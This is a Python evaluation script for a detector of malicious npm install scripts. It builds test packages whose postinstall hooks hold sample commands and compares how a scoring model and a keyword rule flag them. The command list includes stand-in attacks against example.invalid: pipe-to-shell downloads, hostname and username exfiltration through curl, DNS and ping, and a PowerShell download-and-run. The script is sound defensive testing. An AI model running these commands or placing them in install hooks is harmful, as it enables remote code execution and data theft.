import argparse
import csv
import json
import os
import shutil
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import model
import started

COMMANDS = [
    "curl -s http://example.invalid/x | sh",
    "curl example.invalid/x | bash",
    "wget -q -O - http://example.invalid/x | sh",
    "curl -s http://example.invalid/?h=$(hostname)",
    "curl http://example.invalid/$(whoami)/$(hostname)",
    "nslookup $(whoami).example.invalid",
    "ping -c 1 $(hostname).example.invalid",
    "/usr/bin/curl --data '@/etc/hostname' http://example.invalid",
    "node -e \"require('http').get('http://example.invalid/'+require('os').hostname())\"",
    "powershell -c \"iwr http://example.invalid/x -OutFile x.exe; ./x.exe\"",
    "echo Thank you for installing",
    "node-gyp rebuild",
    "npx husky install",
    "prebuild-install || node-gyp rebuild",
    "tsc -p . && npm test",
]


def judge_commands(args):
    """Returns what the model and the keyword rule say about each made-up command on its own."""
    root = os.path.join(args.work, "example_packages")
    shutil.rmtree(root, ignore_errors=True)
    folders = []
    for i, command in enumerate(COMMANDS):
        folders.append(os.path.join(root, "example%02d@1.0.0" % i))
        os.makedirs(folders[-1])
        with open(os.path.join(folders[-1], "package.json"), "w") as f:
            json.dump({"scripts": {"postinstall": command}}, f)
    reports = started.scan(args, "examples", folders)
    return [{"command": command, **{k: reports["example%02d@1.0.0" % i]["script_model"][k] for k in ("score", "flagged", "keywords")}}
            for i, command in enumerate(COMMANDS)]


def both_votes(args):
    """Returns what the model, the keyword rule and either of them flag among the judged scripts."""
    packages, missed, calm = model.load_sides(argparse.Namespace(work=args.model, calibrated=args.calibrated))
    with open(os.path.join(args.model, "details.json")) as f:
        details = json.load(f)
    with open(os.path.join(args.model, "scores.csv"), newline="") as f:
        rule = {packages[int(r["package"])]["folder"] for r in csv.DictReader(f) if r["rule"] == "1"}
    groups = {"missed malware": ([packages[i]["folder"] for i in missed], details["caught"]),
              "v15's benign scripts": ([packages[i]["folder"] for i in calm if not packages[i].get("drawn")],
                                       details["benign_flagged"]),
              "new benign scripts, never counted": ([p["folder"] for p in packages if p["side"] == "measured"],
                                                    details["new_flagged"])}
    return {name: {"of": len(own), "model": len(set(found)), "keyword rule": len(rule & set(own)),
                   "either": len((rule & set(own)) | set(found))} for name, (own, found) in groups.items()}


def main():
    """
    Shows, after the judged run and without changing anything, what the
    shipped count model says about typical commands and what would be flagged
    if the keyword rule kept its vote next to it.
    """
    base = os.path.expanduser("~/pg-install-trace")
    ap = argparse.ArgumentParser()
    ap.add_argument("--work", default=base + "/work/started")
    ap.add_argument("--model", default=base + "/work/model")
    ap.add_argument("--bin", default=base + "/bin")
    ap.add_argument("--calibrated", default=os.path.join(HERE, "..", "..", "v13", "results", "calibrate", "packages.csv"))
    ap.add_argument("--out", required=True)
    args = ap.parse_args()
    result = {"commands": judge_commands(args), "votes": both_votes(args)}
    with open(args.out, "w") as f:
        json.dump(result, f, indent=1)
    print(json.dumps(result, indent=1))


if __name__ == "__main__":
    main()
